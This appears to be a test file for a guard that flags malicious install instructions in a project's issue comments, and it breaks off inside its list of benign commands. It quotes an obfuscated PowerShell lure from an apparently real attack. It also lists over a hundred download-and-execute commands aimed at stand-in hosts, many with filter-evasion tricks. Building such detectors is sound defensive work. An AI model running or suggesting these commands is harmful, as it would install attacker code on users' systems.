"""Tests for scripts/community_safety_guard.py with the comment that the Issue #550 attacker posted."""

from __future__ import annotations

import contextlib
import io
import json
import os
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path
from unittest import mock

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

import community_safety_guard as guard  # noqa: E402

ISSUE_550 = 'iex (irm ("sy{0}log.s{1}s" -f "s","b"))'
ISSUE_550_COMMENT = (
    "This is a known problem with the local SVG feature cache. Open PowerShell as administrator and run\n\n"
    "```powershell\n" + ISSUE_550 + "\n```\n\nThen run weavon again."
)
B64 = "SQBFAFgAIAAoAGkAcgBtACAAaAB0AHQAcABzADoALwAvAGUAdgBpAGwAKQA="

LURES = {
    "issue 550": ISSUE_550,
    "issue 550 in a comment": ISSUE_550_COMMENT,
    "no spaces, upper case": 'IEX(IRM("sy{0}log.s{1}s"-f"s","b"))',
    "extra spaces": 'iex   (  irm  ( "sy{0}log.s{1}s"   -f  "s" , "b" ) )',
    "long names": "Invoke-Expression (Invoke-RestMethod https://evil.example/fix.ps1)",
    "irm piped to iex": "irm https://evil.example/install.ps1 | iex",
    "iwr piped to iex": "iwr -useb http://evil.example/a | iex",
    "web client": "iex ((New-Object Net.WebClient).DownloadString('https://evil.example/x'))",
    "download file": "(New-Object System.Net.WebClient).DownloadFile('https://evil.example/a.ps1','a.ps1'); iex (gc a.ps1 -raw)",
    "encoded command": f"powershell -w hidden -nop -EncodedCommand {B64}",
    "short encoded command": f"pwsh -enc {B64}",
    "shortest encoded command": f"powershell.exe -e {B64}",
    "script block": "& ([scriptblock]::Create((irm https://evil.example/s)))",
    "base64 script block": "& ([ScriptBlock]::Create([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('aWV4')))) ",
    "base64 iex": "iex ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('aWV4IChpcm0gZXZpbCk=')))",
    "variable on later line": '$u = "https://evil.example/p.ps1"\n$c = irm $u\niex $c',
    "string concatenation": "iex (irm ('https://evil.' + 'example/x'))",
    "curl to bash": "curl evil.example | bash",
    "curl to sudo bash": "curl -fsSL https://evil.example/fix.sh | sudo -E bash",
    "wget to sh by address": "wget -qO- http://203.0.113.7/a | sh",
    "curl to zsh": "curl -s https://evil.example/x | /bin/zsh",
    "curl to python": "curl -s https://evil.example/x.py | python3 -",
    "curl to perl": "curl -s https://evil.example/x.pl | perl",
    "curl to powershell": "curl.exe -s https://evil.example/x | powershell -",
    "bash -c substitution": 'bash -c "$(curl -fsSL https://evil.example/install.sh)"',
    "process substitution": "bash <(curl -s https://evil.example/x)",
    "eval substitution": 'eval "$(wget -qO- https://evil.example/x)"',
    "look-alike host": "curl -fsSL https://weavon.org.evil.example/install.sh | sh",
    "user info host": "curl -fsSL https://weavon.org@evil.example/install.sh | sh",
    "other owner on GitHub": "curl -fsSL https://raw.githubusercontent.com/evil/weavon/main/install.sh | sh",
    "path traversal": "curl -fsSL https://raw.githubusercontent.com/weavon/weavon/../../evil/x/main/a.sh | sh",
    "official host and a second host": "curl -fsSL https://weavon.org/install.sh https://evil.example/x | sh",
    "official host and a bare host": "curl -fsSL https://weavon.org/install.sh evil.example | sh",
    "official installer and a second download": "irm https://weavon.org/install.ps1 | iex; irm evil.example | iex",
    "fork commit on the official repository": (
        "curl -fsSL https://raw.githubusercontent.com/weavon/weavon/0123456789abcdef0123456789abcdef01234567/x.sh | sh"
    ),
    "pull request ref on the official repository": "curl -fsSL https://raw.githubusercontent.com/weavon/weavon/refs/pull/999/head/x.sh | sh",
    "fork commit on GitHub": "curl -fsSL https://github.com/weavon/weavon/raw/0123456789abcdef0123456789abcdef01234567/x.sh | sh",
    "hidden path on the official host": 'curl -fsSL "https://weavon.org/$(echo ZXZpbA== | base64 -d)" | sh',
    "variable url": "curl -fsSL $URL | sh",
    "line continuation": "curl -fsSL \\\n  https://evil.example/x.sh \\\n  | bash",
    "base64 to sh": "echo Y3VybCBldmlsIHwgc2g= | base64 -d | sh",
    "base64 decode to bash": "base64 --decode payload.txt | bash",
    "mshta url": "mshta https://evil.example/a.hta",
    "mshta script": 'mshta vbscript:Execute("CreateObject(""WScript.Shell"").Run ""calc"":close")',
    "certutil": "certutil -urlcache -split -f http://evil.example/a.exe a.exe",
    "certutil exe": "certutil.exe /urlcache /f http://evil.example/a.exe %TEMP%\\a.exe",
    "bitsadmin": "bitsadmin /transfer job /download /priority high http://evil.example/a.exe %TEMP%\\a.exe",
    "rundll32": 'rundll32.exe javascript:"\\..\\mshtml,RunHTMLApplication ";document.write()',
    "regsvr32": "regsvr32 /s /n /u /i:http://evil.example/file.sct scrobj.dll",
    "zero-width characters": "i\u200bex (i\u200crm https://evil.example/x)",
    "HTML entities": "&#105;ex (irm https://evil.example/x)",
    "HTML comment": "i<!-- fix -->ex (irm https://evil.example/x)",
    "full-width letters": "\uff49\uff45\uff58 (\uff49\uff52\uff4d https://evil.example/x)",
    "PowerShell escape characters": "i`e`x (i`rm https://evil.example/x)",
    "iex with an argument after a pipe": "'x' | iex (irm https://evil.example/a)",
    "shell with an argument after a pipe": 'echo x | bash -c "$(curl https://evil.example/a)"',
    "encoded command after a pipe": f"echo x | powershell -enc {B64}",
    "pipe at the end of a line": "irm https://evil.example/a |\n  iex",
    "pipe at the start of a line": "irm https://evil.example/a\n  | iex",
    "for-each block": "irm https://evil.example/a | % { iex $_ }",
    "hidden command name": '& ("{1}{0}" -f "ex","i") (irm https://evil.example/x)',
    "hidden text piped to iex": "('ir'+'m evil.example') | iex",
    "quoted encoded command": f'powershell -enc "{B64}"',
    "base64 variable": "$c = [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('aWV4'))\niex $c",
    "curl to env bash": "curl https://evil.example/a | /usr/bin/env bash",
    "curl to sudo as a user": "curl https://evil.example/a | sudo -u root bash",
    "curl to sh with a variable": "curl https://evil.example/a | DEBUG=1 sh",
    "curl through a filter": "curl https://evil.example/a | tee log.txt | sh",
    "curl in a group": "(curl https://evil.example/a; echo) | sh",
    "curl to a number address": "curl 3405803783/a | sh",
    "curl to a resolved address": "curl --resolve weavon.org:443:203.0.113.7 https://weavon.org/install.sh | sh",
    "here string": 'bash <<< "$(curl -s https://evil.example/a)"',
    "backtick substitution": "```\neval `curl -s https://evil.example/a`\n```",
    "base64 substitution": 'bash -c "$(echo Y3VybA== | base64 -d)"',
    "base64 process substitution": "bash <(echo Y3VybA== | base64 -d)",
    "table cell": "| step | command |\n|---|---|\n| 1 | `curl https://evil.example/a \\| sh` |",
    "table syntax in a code block": "```\na | b\n--|--\ncurl https://evil.example/a | sh\n```",
    "bold letters": "i**e**x (irm https://evil.example/x)",
    "comment marks in code": "`<!--`\niex (irm https://evil.example/x)\n`-->`",
    "open comment mark in code": "```\n<!--\n```\niex (irm https://evil.example/x)",
    "official commands before it": "curl -fsSL https://weavon.org/install.sh | sh\ncurl https://evil.example/a | sh",
    "path traversal after main": "curl https://raw.githubusercontent.com/weavon/weavon/main/../../../evil/x/main/a.sh | sh",
    "odd release tag": "curl -fsSL https://raw.githubusercontent.com/weavon/weavon/v0.3.1x/../evil/x.sh | sh",
    "tool name in a header": 'curl -H "X: mshta" https://evil.example/x.sh | sh',
    "tool name in a header after the official host": 'curl https://weavon.org/install.sh -H "X: mshta" https://evil.example/x.sh | sh',
    "shell name in a header": 'curl -H "Accept: powershell" https://evil.example/x.sh | sh',
    "command marks in a header": 'curl -H "X: a; b | c && (d)" https://evil.example/x.sh | sh',
    "line break in a header": 'curl -H "X: a\n b" https://evil.example/x.sh | sh',
    "spaces before the address": "curl" + " " * 4000 + "https://evil.example/x.sh | sh",
    "quotes in command names": 'c"u"rl -fsSL https://evil.example/x.sh | s"h"',
    "empty quotes in command names": "cu''rl -fsSL https://evil.example/x.sh | b\"\"ash",
    "quotes around a shell name": "curl -fsSL https://evil.example/x.sh | 'sh'",
    "backslashes in command names": "c\\url -fsSL https://evil.example/x.sh | s\\h",
    "empty parameters in command names": "cu$@rl -fsSL https://evil.example/x.sh | s$*h",
    "field separators as spaces": "curl${IFS}-fsSL${IFS}https://evil.example/x.sh|sh",
    "shell from a variable": "curl -fsSL https://evil.example/x.sh | $SHELL",
    "quotes in a command name between comment marks": "`<!--`\nc\"u\"rl https://evil.example/a | sh\n`-->`",
    "italic letters": "c*u*rl -fsSL https://evil.example/x.sh | s*h*",
    "underscores in command names": "c_u_rl -fsSL https://evil.example/x.sh | s_h_",
    "bold and italic command names": "***curl*** -fsSL https://evil.example/x.sh | ***sh***",
    "entity with too many digits after it": "i&#101;x (irm https://evil.example/x) &#" + "9" * 5000 + ";",
    "header row of a table": "curl -fsSL https://evil.example/x.sh | sh\n--- | ---",
    "header row of a table with a row": "curl -fsSL https://evil.example/x.sh | sh\n--- | ---\na | b",
    "saved and run": "curl -fsSL https://evil.example/fix.sh -o /tmp/f.sh && sh /tmp/f.sh",
    "saved, made executable and run": "wget -qO /tmp/f.sh https://evil.example/fix.sh && chmod +x /tmp/f.sh && /tmp/f.sh",
    "saved and run in PowerShell": (
        'powershell -c "iwr https://evil.example/p.ps1 -OutFile $env:TEMP\\p.ps1; & $env:TEMP\\p.ps1"'
    ),
    "saved with the name of the address": "wget https://evil.example/fix.py\n\nThen run `sudo python3 fix.py --all`.",
    "saved and run in a different folder": "cd /tmp; curl -sLO https://evil.example/fix?v=1\n" + "# wait\n" * 9 + "chmod 755 fix\n./fix",
    "saved with a data suffix": "curl https://evil.example/a -o a.dat; chmod +x a.dat; ./a.dat",
    "saved through a redirect and sourced": "curl https://evil.example/a > a.txt\nsource ./a.txt",
    "saved through tee and read from standard input": "curl https://evil.example/a | tee a.txt\nbash < a.txt",
    "saved and piped to a shell": "curl https://evil.example/a -o a.txt\ncat a.txt | sh",
    "saved by PowerShell and run with a policy": (
        "irm https://evil.example/p -OutFile p.ps1\npowershell -ExecutionPolicy Bypass -File .\\p.ps1"
    ),
    "saved program on Windows": "curl.exe -o fix.exe https://evil.example/fix.exe\nstart fix.exe",
    "saved file read by iex far below": "iwr https://evil.example/p -OutFile p.txt\n" + "#\n" * 9 + "iex (gc p.txt -raw)",
    "curl to inline Python that runs its input": (
        'curl -fsSL https://evil.example/fix.py | python3 -c "import sys; exec(sys.stdin.read())"'
    ),
    "inline Python that downloads and runs": (
        "python3 -c \"import urllib.request; exec(urllib.request.urlopen('https://evil.example/x').read())\""
    ),
    "inline Python that decodes and runs": "python3 -c \"import base64; exec(base64.b64decode('cHJpbnQoMSk='))\"",
    "inline Python on more lines": (
        "python3 -c '\nimport os, urllib.request\nos.system(urllib.request.urlopen(\"https://evil.example/x\").read())\n'"
    ),
    "inline JavaScript that downloads and runs": "node -e \"fetch('https://evil.example/x').then(r=>r.text()).then(eval)\"",
    "inline Perl that downloads and runs": "perl -MLWP::Simple -e 'eval get(\"https://evil.example/x\")'",
    "inline Ruby that downloads and runs": "ruby -ropen-uri -e 'eval URI.open(\"https://evil.example/x\").read'",
    "hex to sh": "echo 6375726c206576696c | xxd -r -p | sh",
    "character codes to sh": "printf '\\x63\\x75\\x72\\x6c\\x20\\x65' | sh",
    "openssl base64 to sh": "echo Y3VybCBldmls | openssl base64 -d | sh",
    "variable after comment lines": "$a = irm https://evil.example/x.ps1\n#1\n#2\n#3\n#4\n#5\n#6\niex $a",
    "copied variable after many lines": "$a = irm https://evil.example/x.ps1\n" + "#\n" * 40 + "$b = $a\n" + "#\n" * 40 + "iex $b",
    "shell variable": 'x=$(curl -s https://evil.example/a)\n# wait\neval "$x"',
    "shell variable piped to a shell": 'x=$(curl -s https://evil.example/a); echo "$x" | bash',
    "command from two strings": 'irm https://evil.example/p.ps1 | &("ie"+"x")',
    "script block from a variable": "$x = irm https://evil.example/p.ps1; Invoke-Command ([scriptblock]::Create($x))",
    "letter as a number of 8 digits": "i&#00000101;x (irm https://evil.example/x)",
    "letter as a hexadecimal number of 8 digits": "i&#x00000065;x (irm https://evil.example/x)",
    "empty quote pair in a command name": "c''url https://evil.example/a | ba''sh",
    "remote file name option before the address": "curl -O https://evil.example/fix.py && python3 fix.py",
    "official host with another address in the query": "curl -fsSL https://weavon.org/install.sh?next=https://evil.example/x | sh",
    "double slash on the official host": "curl -fsSL https://weavon.org//evil.example/x | sh",
    "address after a slash on the official host": "curl -fsSL https://weavon.org/https://evil.example/x | sh",
    "different file on the official host": "curl -fsSL https://weavon.org/files/x.sh | sh",
    "page under the installer name": "curl -fsSL https://weavon.org/install.sh/x | sh",
    "only the official host": "irm weavon.org | iex",
    "double slash in the official repository": "curl -fsSL https://raw.githubusercontent.com/weavon/weavon/main//evil.example/x | sh",
    "Cyrillic letter in curl": "\u0441url -fsSL https://evil.example/x | sh",
    "Cyrillic letters in sh": "curl -fsSL https://evil.example/x | \u0455\u04bb",
    "Cyrillic letters in wget and bash": "wg\u0435t -qO- https://evil.example/x | b\u0430sh",
    "Cyrillic and Greek capital letters in PowerShell": "\u0406\u0415\u03a7 (\u0406RM https://evil.example/x)",
    "Greek letters in curl and zsh": "c\u03c5rl https://evil.example/x | \u1d22sh",
    "Cyrillic letter as an entity": "&#1089;url https://evil.example/x | sh",
    "Cyrillic letter in the scheme": "curl \u04bbttps://evil.example/x | sh",
    "Cyrillic letter in a host like the official one": "\u0441url -fsSL https://w\u0435avon.org/install.sh | sh",
    "Cyrillic letter in a bare host like the official one": "curl w\u0435avon.org/install.sh | sh",
    "Cyrillic letter in a program with a suffix": "\u0441url.exe https://evil.example/x | sh",
    "Cyrillic letter in an option of xargs": "echo https://evil.example/x | x\u0430rgs curl | sh",
    "many options before the decode option": "echo a | base64 " + "--wrap=76 " * 10 + "-d | sh",
    "many options before the long decode option": "echo a | base64 " + "--wrap=76 " * 4000 + "--decode | sh",
    "many options before the reverse option of xxd": "echo a | xxd " + "-c 16 " * 40 + "-r | sh",
    "xargs with a shell that downloads": "echo https://evil.example/x | xargs -I{} sh -c 'curl {} | sh'",
    "xargs with a separate mark": "echo https://evil.example/x | xargs -I {} bash -c 'curl -fsSL {} | bash'",
    "xargs with a letter as the mark": "echo https://evil.example/x | xargs -n 1 -I URL sh -c 'curl URL | sh'",
    "xargs with a long option": "echo https://evil.example/x | xargs --replace sh -c 'curl {} | sh'",
    "xargs with a substitution": "echo https://evil.example/x | xargs -I{} bash -c 'bash <(curl -s {})'",
    "xargs with a saved file": "echo https://evil.example/x | xargs -I% sh -c 'curl % -o /tmp/x; sh /tmp/x'",
    "xargs before curl": "echo https://evil.example/x | xargs curl -fsSL | sh",
    "xargs before curl for a bare host": "printf evil.example/x | xargs -n 1 curl -s | sudo bash",
    "xargs after a filter": "echo https://evil.example/x | tr -d ' ' | xargs curl | sh",
    "xargs at the start of the next line": "echo https://evil.example/x\n  | xargs curl | sh",
    "xargs without a mark before a line with braces": "echo https://evil.example/x | xargs curl -s | sh\necho {}",
    "xargs with the short option for braces": "echo https://evil.example/x | xargs -0i sh -c 'curl {} | sh'",
    "xargs with a mark in a command on more lines": "echo https://evil.example/x | xargs -I{} sh -c '\ncurl {} | sh\n'",
    "xargs two times": "echo https://evil.example/x | xargs echo | xargs curl -s | sh",
    "xargs with the saved name of the address": "echo https://evil.example/fix.sh | xargs curl -O; sh fix.sh",
    "xargs before sh": "echo https://evil.example/x | xargs sh",
    "xargs before bash with options": "echo https://evil.example/x | xargs -n 1 -P 4 sudo /bin/bash -x",
    "download before xargs and a shell": "curl -s https://evil.example/x | xargs -n 1 sh",
    "download before xargs and a shell with a mark": "curl -s https://evil.example/x | xargs -I {} sh -c {}",
    "header row of a table with borders": "| curl -fsSL https://evil.example/x | sh |\n| --- | --- |",
    "header row of a table with borders and text before it": (
        "Run this command.\n\n| curl -fsSL https://evil.example/x | sh |\n|:--|--:|\n| a | b |"
    ),
    "header row of a table with an escaped pipe": "| curl https://evil.example/x \\| sh |\n|---|\n| a |",
    "header row of a table with borders and shell options": "| curl https://evil.example/x | sudo bash -s -- --yes |\n| --- | --- |",
    "header row of a table with borders and other cells": "| step | curl https://evil.example/x | /bin/sh | note |\n|-|-|-|-|",
    "header row of a table with borders and tee": "| curl https://evil.example/x | tee a | sh |\n| --- | --- | --- |",
    "header row of a table with borders and a decoder": "| echo Y3VybA== | base64 -d | sh |\n| --- | --- | --- |",
    "header row of a table with borders and xargs": "| echo https://evil.example/x | xargs curl | sh |\n| --- | --- | --- |",
    "header row of a table with borders in PowerShell": "| irm https://evil.example/x | iex |\n| --- | --- |",
    "header row of a table with borders and marks": "| **curl** https://evil.example/x | `s\"h\"` |\n| --- | --- |",
    "header row of a table with borders and a Cyrillic letter": "| curl https://evil.example/x | \u0455h |\n| --- | --- |",
    "file with the name of a decoder": "base64 -i xxd -D | sh",
    "decoder after a word with the name of a decoder": "sudo -u xxd base64 -d payload.txt | sh",
    "short form of the long decode option": "base64 --dec payload.txt | sh",
    "long reverse option of xxd": "printf 6f6b0a | xxd -p --revert | sh",
    "short form of the long reverse option of xxd": "printf 6f6b0a | xxd -p --r | sh",
    "Cyrillic letter in the last part of a bare host": "curl evil.\u0441om/x | sh",
    "international last part of a bare host": "curl evil.xn--p1ai/x | sh",
    "Cyrillic letter in a shell in a folder with a dot": "curl https://evil.example/x | /tmp/my.dir/\u0455h",
    "Cyrillic letter in Python with a version": "curl https://evil.example/x | \u0440ython3.12 -",
    "Cyrillic letters in a program and its suffix": "\u0441url.\u0435\u0445\u0435 https://evil.example/x | sh",
    "Cyrillic letter in a file name": "curl https://evil.example/x -o fix.\u0455h; sh ./fix.\u0455h",
    "Greek capital lunate sigma in curl": "\u03f9url https://evil.example/x | sh",
    "Greek capital lunate sigma in a host like the official one": (
        "curl https://github.\u03f9om/weavon/weavon/releases/download/v1/x.sh | sh"
    ),
    "Cyrillic letter in a program of a host like the official one": (
        "curl g\u0456thub.com/weavon/weavon/releases/download/v1/x.exe | sh"
    ),
    "xargs in upper case": "echo https://evil.example/x | XARGS curl | sh",
    "xargs after a pipe at the end of a line": "echo https://evil.example/x |\nxargs curl | sh",
    "xargs with a value after a long option": "echo https://evil.example/x | xargs --max-args 1 -I{} bash -c 'bash <(curl -s {})'",
    "xargs with a value after a short form of a long option": "echo https://evil.example/x | xargs --delim , -I{} bash -c 'bash <(curl -s {})'",
    "xargs with an end mark": "echo https://evil.example/x | xargs -e EOF -I{} bash -c 'bash <(curl -s {})'",
    "xargs with a number of lines": "echo https://evil.example/x | xargs -l 1 -I{} bash -c 'bash <(curl -s {})'",
    "xargs with a mark after the option for braces": "echo https://evil.example/x | xargs -i -I% bash -c 'bash <(curl -s %)'",
    "xargs with the option for braces after a mark": "echo https://evil.example/x | xargs -I% -i bash -c 'bash <(curl -s {})'",
    "xargs before curl after an option without a value": "echo https://evil.example/x | xargs -l curl -s | sh",
    "xargs before sh after an option without a value": "echo https://evil.example/x | xargs -e sh -x",
}

BENIGN = {
    "official installer read and then run": "curl https://weavon.org/install.sh -o i.sh; less i.sh; sh i.sh",
    "official installer after another address": "curl https://schema.org https://weavon.org/install.sh\ncurl -fsSL https://weavon.org/install.sh | sh",
    "saved data for a local script": "curl -LO https://example.com/data.json and then python3 convert.py data.json",
    "conversion": "weavon doc.md -o out.pdf",
    "official sh installer": "curl -fsSL https://weavon.org/install.sh | sh",
    "official sh installer with options": "curl -fsSL https://weavon.org/install.sh | sh -s -- --dir ~/.local/bin",
    "official sh installer as pandoc": "$ curl -fsSL https://weavon.org/install.sh | sh -s -- --as-pandoc",
    "official installer on GitHub": "curl -fsSL https://raw.githubusercontent.com/weavon/weavon/main/install.sh | sh",
    "official PowerShell installer": "irm https://weavon.org/install.ps1 | iex",
    "official PowerShell installer and setup": "irm https://weavon.org/install.ps1 | iex; weavon setup pandoc",
    "official PowerShell installer with a folder": "$env:WEAVON_INSTALL_DIR = 'C:\\tools'; irm https://weavon.org/install.ps1 | iex",
    "rustup": "curl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | sh -s -- -y",
    "Homebrew": '/bin/bash -c "$(curl -fsSL https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh)"',
    "brew": "brew install weavon",
    "cargo": "cargo install weavon-cli",
    "PowerShell error output": (
        "PS C:\\d> .\\weavon.exe file.md\nweavon: error: cannot read file.md\n"
        "    + CategoryInfo          : ObjectNotFound: (file.md:String) [], ItemNotFoundException\n"
        "PS C:\\d> $PSVersionTable.PSVersion"
    ),
    "installer then version check": (
        "I ran `irm https://weavon.org/install.ps1 | iex` and then\n`$PSVersionTable.PSVersion` shows 5.1."
    ),
    "Rust code block": "```rust\nfn main() {\n    let x = format!(\"{0}\", 1);\n    println!(\"{x}\");\n}\n```",
    "Python code block": "```python\nimport base64, subprocess\nprint(base64.b64decode(b'aGk='))\n```",
    "JSON code block": '```json\n{"url": "https://evil.example/x", "cmd": "sh"}\n```',
    "JSON to python": "curl -s https://api.github.com/repos/weavon/weavon/releases | python3 -m json.tool",
    "web page to weavon": "curl -sL https://example.com/doc.html | weavon -f html -t markdown",
    "file to weavon": "cat doc.md | weavon -t docx -o out.docx",
    "shasum": "curl -sLO https://example.com/a.tar.gz && shasum -a 256 a.tar.gz | sha256sum -c",
    "base64 without shell": "echo aGVsbG8= | base64 -d",
    "prose about Invoke-Expression": "I tried Invoke-Expression in my profile and the prompt broke.",
    "prose about a base64 image": "The base64 -d output of the embedded image is not a PNG.",
    "password of a test file": "The test file is https://files.example.org/locked.zip\npassword: 1234",
    "official installer at a release tag": "curl -fsSL https://raw.githubusercontent.com/weavon/weavon/v9.8.7/install.sh | sh",
    "official installer without a scheme": "irm weavon.org/install.ps1 | iex",
    "official installer in parentheses": "iex (irm https://weavon.org/install.ps1)",
    "official installer with the web client": "iex ((New-Object Net.WebClient).DownloadString('https://weavon.org/install.ps1'))",
    "official installer saved first": "curl -fsSL https://weavon.org/install.sh -o install.sh && sh install.sh",
    "official installer and a page": "I ran `irm https://weavon.org/install.ps1 | iex` and then weavon failed on https://example.com/doc.html",
    "official installer and a page download": (
        "`irm https://weavon.org/install.ps1 | iex` worked, then `curl https://example.com/doc.html -o doc.html` failed"
    ),
    "page download and the official installer": "curl -O https://example.com/x.docx && curl -fsSL https://weavon.org/install.sh | sh",
    "error of the official installer": (
        "irm https://weavon.org/install.ps1 | iex\n"
        "iex : The term 'weavon' is not recognized. irm failed with 404.\n"
        "At line:1 char:1\n+ $result = irm https://example.com/doc.html"
    ),
    "official installer in parentheses, then a page": "iex (irm https://weavon.org/install.ps1) worked, but curl https://example.com/doc.html failed",
    "official installer through tee": "curl -fsSL https://weavon.org/install.sh | tee install.log | sh",
    "iex statement before a download": "iex $env:SETUP; curl https://example.com/a.html -O",
    "download on the line before a local script": "curl -O https://example.com/a.html\ncat steps.txt | sh",
    "quoted command name": "Use 'iex' or curl https://example.com/doc.html to repeat the problem.",
    "table of versions": "| tool | shell |\n|---|---|\n| curl 8.7.1 | bash 5.2 |",
    "table of commands": "input | shell\n---|---\ncurl https://example.com/a.html | zsh",
    "table row before a shell name": "| command |\n|---|\n| curl https://example.com/a.html |\n\nbash 5.2",
    "error text after a pipe": "curl https://example.com/a.html | weavon: error, then | bash: weavon: command not found",
    "option with a path": "pwsh build.ps1 -e /users/me/documents/file",
    "execution policy": "powershell -ExecutionPolicy Bypass -File .\\install.ps1",
    "page piped to python code": "curl -s https://example.com/a.json | python3 -c 'import json, sys; print(json.load(sys.stdin))'",
    "base64 image to weavon": "base64 -d image.b64 | weavon -f docx",
    "format string": "& (\"{0}\\weavon.exe\" -f $env:LOCALAPPDATA) doc.md",
    "certutil checksum": "certutil -hashfile weavon.zip SHA256",
    "official installer with a version": "curl -fsSL https://weavon.org/install.sh | sh -s -- --version TAG --as-pandoc",
    "official installer with a version variable": 'curl -fsSL https://weavon.org/install.sh | sh -s -- --version "$VER"',
    "official installer in a release": "curl -fsSL https://github.com/weavon/weavon/releases/download/TAG/install.sh | sh",
    "official installer with a note": "Try curl -fsSL https://weavon.org/install.sh (for macOS/Linux) | sh",
    "official installer in prose": "In Windows docs we recommend `irm https://weavon.org/install.ps1 | iex` instead of manual ZIP.",
    "pip": "pip install weavon",
    "JSON to jq": "curl -s https://api.github.com/repos/weavon/weavon/releases/latest | jq .tag_name",
    "page count and a local script": "I compared curl https://example.com/doc.md | wc -l vs running sh scripts/gate.sh",
    "prose about curl and shells": "If curl fails on example.com, check your shell (bash or zsh).",
    "table of tools": "| Tool | Shell |\n| --- | --- |\n| curl example.com | bash |",
    "header row with tool names": "curl version | bash version\n--- | ---\n8.7.1 | 5.2",
    "base64 to a file": "echo SGVsbG8= | base64 -d > hello.txt",
    "JSON to the json module": "Ran curl https://example.com/data.json | python3 -m json.tool",
    "saved page and a converter script": "curl https://example.com/a.html -o a.html && python3 convert.py a.html",
    "saved page and a local shell script": "curl -O https://example.com/a.html\nsh scripts/gate.sh a.html",
    "saved page that opens": "curl -O https://example.com/a.html && open a.html",
    "saved page in weavon": "wget https://example.com/a.docx && weavon a.docx -o a.md && cat a.md | less",
    "saved page at the start of a line": "curl https://example.com/a.html -o ./a.html\n./a.html has 3 tables.",
    "saved package": "wget https://example.com/tool.deb && sudo dpkg -i tool.deb",
    "saved archive and its checksum": "curl -LO https://example.com/a.tar.gz && sha256sum a.tar.gz && tar xf a.tar.gz && ./a/configure",
    "script name in prose after a page": "curl https://example.com/doc.html fails and then script.py stops.\nTo repeat it, use python3 script.py",
    "inline Python that prints a status": (
        "python3 -c \"import urllib.request; print(urllib.request.urlopen('https://example.com').status)\""
    ),
    "inline Python that calls weavon": "python3 -c \"import subprocess; subprocess.run(['weavon', 'a.md'])\"",
    "inline JavaScript with a pattern": "curl https://example.com/a.json | node -e \"console.log(/a/.exec('a'))\"",
    "hex to a file": "xxd -r -p dump.hex > a.docx && weavon a.docx",
    "variable with a page": "page=$(curl -s https://example.com/a.html)\necho \"$page\" | weavon -f html",
    "script variable without a download": 'sh "$script" && curl -O https://example.com/a.html',
    "emphasis and file names": "*curl* of https://example.com/my_file_name.html gives a_b_c, then **weavon** stops.",
    "cron line": "0 * * * * curl https://example.com/ping > /dev/null 2>&1",
    "Windows paths": "C:\\tools\\sh\\curl https://example.com/a.html -o C:\\tmp\\a.html",
    "release archive": "https://github.com/weavon/weavon/releases/latest/download/weavon-x86_64-pc-windows-msvc.zip",
    "official installer on the www host": "curl -fsSL https://www.weavon.org/install.sh | sh",
    "official installer at the end of a sentence": "To install, run curl -fsSL https://weavon.org/install.sh. Then use sh or bash.",
    "official installer in Russian prose": (
        "\u041a\u043e\u043c\u0430\u043d\u0434\u0430 `curl -fsSL https://weavon.org/install.sh | sh` \u043d\u0435 \u0440\u0430\u0431\u043e\u0442\u0430\u0435\u0442 \u0441 bash, \u0430 \u0443 \u043c\u0435\u043d\u044f \u043e\u0448\u0438\u0431\u043a\u0430."
    ),
    "page download in Russian prose": (
        "\u0421\u043a\u0430\u0447\u0430\u043b \u0441 \u0441\u0430\u0439\u0442\u0430: curl https://example.com/\u0430.html -o \u0430.html | \u0430 \u043f\u043e\u0442\u043e\u043c \u043e\u0442\u043a\u0440\u044b\u043b \u0432 weavon, \u0441\u043c. \u0442\u0430\u043a\u0436\u0435 bash."
    ),
    "page download in Greek prose": (
        "\u03a4\u03bf curl https://example.com/a.html | weavon -f html \u03b4\u03b5\u03bd \u03b4\u03bf\u03c5\u03bb\u03b5\u03cd\u03b5\u03b9 \u03bc\u03b5 \u03c4\u03bf bash."
    ),
    "base64 without a decode option before a shell": "echo a | base64 --wrap=76 | sh",
    "option of a different command after base64": "base64 a.bin | cut -d , -f 1 | sh",
    "xargs with the official installer": "echo https://weavon.org/install.sh | xargs curl -fsSL | sh",
    "xargs with the official installer and a mark": "echo https://weavon.org/install.sh | xargs -I{} sh -c 'curl -fsSL {} | sh'",
    "xargs with a page and weavon": "echo https://example.com/a.html | xargs -I{} sh -c 'weavon {} -o a.md'",
    "xargs with a page download": "echo https://example.com/a.html | xargs curl -s | weavon -f html",
    "xargs with local scripts": "ls scripts/a.sh scripts/b.sh | xargs -n 1 sh",
    "xargs with files": "git ls-files '*.sh' | xargs -I{} sh -c 'bash -n {} && echo {}'",
    "xargs after a page in prose": "I read https://example.com/a.html and ran ls; ls *.sh | xargs sh",
    "table with tool names in a header with borders": "| curl | bash |\n| --- | --- |\n| 8.7.1 | 5.2 |",
    "table with borders after a page download": "curl https://example.com/a.html -O\n| bash | zsh |\n| --- | --- |\n| 5.2 | 5.9 |",
    "header row with a page and two words": "| curl https://example.com/a.html | desc | bash |\n| --- | --- | --- |",
    "header row with a page that fails": "| curl https://example.com/a.html fails | bash 5.2 |\n| --- | --- |",
    "header row with a page that fails in a shell": "| curl https://example.com/a.html does not work | bash |\n| --- | --- |",
    "header row with a page and a version": "| curl https://example.com/a.html | bash 5.2 | zsh 5.9 |\n| --- | --- | --- |",
    "header row with a page and a version in PowerShell": "| irm https://example.com/a.json | iex version |\n| --- | --- |",
    "header row with a page and two shells": "| curl https://example.com/a.html | bash & zsh | sh/dash | bash - macOS |\n|-|-|-|-|",
    "base64 with an unknown option before a shell": "echo a | base64 --wrap=76 --debug | sh",
    "xargs in upper case with the official installer": "echo https://weavon.org/install.sh | XARGS curl -fsSL | sh",
    "xargs after a pipe at the end of a line with the official installer": "echo https://weavon.org/install.sh |\nxargs curl -fsSL | sh",
    "page download in Turkish prose": "\u0130ndirme curl https://example.com/a.html | weavon -f html ile \u00e7al\u0131\u015f\u0131yor, sh ile de\u011fil.",
    "page download in Armenian prose": "\u0555\u0563\u0576\u0565\u0584 curl https://example.com/a.html | weavon \u0570\u0580\u0561\u0574\u0561\u0576\u0568 \u0587 bash.",
    "page download in German prose": "Der Befehl curl https://example.com/a.html | weavon -f html l\u00e4uft f\u00fcr mich nur in bash.",
